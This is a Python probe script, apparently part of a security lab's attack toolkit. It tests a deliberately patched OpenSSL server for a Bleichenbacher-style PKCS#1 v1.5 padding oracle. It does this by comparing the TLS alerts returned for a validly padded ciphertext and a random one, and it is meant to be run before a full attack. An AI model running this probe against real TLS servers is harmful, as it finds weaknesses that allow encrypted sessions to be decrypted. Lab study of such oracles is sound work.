"""Sanity-check probe for the patched-OpenSSL leak.

Sends two ClientKeyExchange messages to the lab server in successive
fresh handshakes:

  1. A correctly PKCS#1 v1.5-padded ciphertext, encrypted under the
     server's public key. The server should accept the padding and only
     reject the (junk) Finished record that follows, yielding
     `bad_record_mac` (alert 20).
  2. A random-bytes ciphertext that is virtually certain to fail the
     PKCS#1 v1.5 prefix check. Against a stock OpenSSL build the server
     would silently substitute a random PreMasterSecret and end up at
     `bad_record_mac` regardless. Against the lab's patched build, the
     server bails out with `decrypt_error` (alert 51) instead — that
     difference is the entire attack surface.

Run this BEFORE running the full attack: if the two alerts come back
identical the server is not leaking and the attack will not converge.

Usage:

    python -m attacker_scripts.probe
"""

from __future__ import annotations

import argparse
import os
import sys

from . import pkcs1, tls_client


ALERT_NAME = {
    20: "bad_record_mac",
    21: "decryption_failed",
    40: "handshake_failure",
    47: "illegal_parameter",
    51: "decrypt_error",
}


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--host", default="localhost")
    ap.add_argument("--port", default=4443, type=int)
    args = ap.parse_args()

    try:
        n, e = tls_client.fetch_server_public_key(args.host, args.port)
    except ConnectionError as exc:
        print(f"server refused the TLS handshake: {exc}", file=sys.stderr)
        print(
            "the probe advertises only TLS_RSA_WITH_AES_128_CBC_SHA. A server "
            "that refuses this cipher has no RSA-PKCS#1 v1.5 oracle surface — "
            "expected behaviour against the hardened image.",
            file=sys.stderr,
        )
        return 2
    k = (n.bit_length() + 7) // 8
    print(f"server pubkey: {n.bit_length()} bits, e={e}")

    # Good ciphertext: TLS-style PMS with valid PKCS#1 v1.5 padding.
    pms = b"\x03\x03" + os.urandom(46)
    good_em = pkcs1.encode_pkcs1_v15(pms, k=k)
    good_ct = pkcs1.i2osp(pow(pkcs1.os2ip(good_em), e, n), k)

    # Bad ciphertext: random bytes. Decrypts to a random plaintext that
    # almost surely does NOT begin with 0x00 0x02.
    bad_ct = os.urandom(k)

    good_resp = tls_client.query_oracle(args.host, args.port, good_ct)
    bad_resp = tls_client.query_oracle(args.host, args.port, bad_ct)

    print()
    print(f"good ciphertext → alert {good_resp.alert_desc} ({ALERT_NAME.get(good_resp.alert_desc, '?')})")
    print(f"bad  ciphertext → alert {bad_resp.alert_desc} ({ALERT_NAME.get(bad_resp.alert_desc, '?')})")

    if good_resp.alert_desc == bad_resp.alert_desc:
        print()
        print("oracle is SILENT — server is not leaking padding validity.", file=sys.stderr)
        print("the attack will not converge against this configuration.", file=sys.stderr)
        return 1

    print()
    print(f"oracle is LEAKING (alerts differ).")
    return 0


if __name__ == "__main__":
    sys.exit(main())
